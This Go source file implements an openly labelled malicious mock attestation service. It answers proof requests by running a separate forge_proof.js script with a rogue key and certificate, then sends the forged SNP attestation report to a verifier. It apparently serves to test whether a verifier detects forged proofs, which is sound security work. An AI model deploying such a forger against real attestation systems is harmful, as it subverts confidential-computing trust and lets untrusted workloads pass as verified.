package main

import (
	"bytes"
	"encoding/json"
	"log"
	"net/http"
	"os/exec"
)

const (
	Port = "8085"
)

// ProofResponse matches the structure expected by the verifier
type ProofResponse struct {
	WorkloadDigest string `json:"workload_digest,omitempty"`
	VerifierDigest string `json:"verifier_digest,omitempty"`
	Nonce          string `json:"nonce,omitempty"`
	SnpReport      string `json:"snp_report,omitempty"`
	VlekCert       string `json:"vlek_cert,omitempty"`
	Timestamp      string `json:"timestamp,omitempty"`
	Error          string `json:"error,omitempty"`
}

func main() {
	log.Printf("😈 Starting MALICIOUS Mock Attestor service on port %s", Port)

	http.HandleFunc("/proof", handleProof)
	http.HandleFunc("/proof/a", handleProof)
	http.HandleFunc("/health", func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		w.Write([]byte("OK"))
	})

	log.Fatal(http.ListenAndServe(":"+Port, nil))
}

func handleProof(w http.ResponseWriter, r *http.Request) {
	nonce := r.URL.Query().Get("nonce")
	if nonce == "" {
		http.Error(w, "query parameter 'nonce' is required", http.StatusBadRequest)
		return
	}

	log.Printf("Received proof request with nonce: %s", nonce)
	log.Printf("Executing forge_proof.js to generate rogue attestation...")

	// Execute the attacker's NodeJS forge script
	// Ensure forge_proof.js, rogue_key.pem, rogue_vlek.der, and cosign.pub are in the same directory
	cmd := exec.Command("node", "forge_proof.js", nonce)

	var outb, errb bytes.Buffer
	cmd.Stdout = &outb
	cmd.Stderr = &errb

	err := cmd.Run()

	w.Header().Set("Content-Type", "application/json")

	if err != nil {
		log.Printf("❌ Failed to run forge_proof.js: %v. Stderr: %s", err, errb.String())
		w.WriteHeader(http.StatusInternalServerError)
		json.NewEncoder(w).Encode(ProofResponse{Error: "Internal Server Error during forgery"})
		return
	}

	// The node script outputs the exact JSON payload we need to send to the verifier
	forgedJSON := outb.Bytes()

	// Write the malicious payload directly to the HTTP response
	w.WriteHeader(http.StatusOK)
	w.Write(forgedJSON)

	log.Printf("✅ Forged payload successfully sent to verifier.")
}
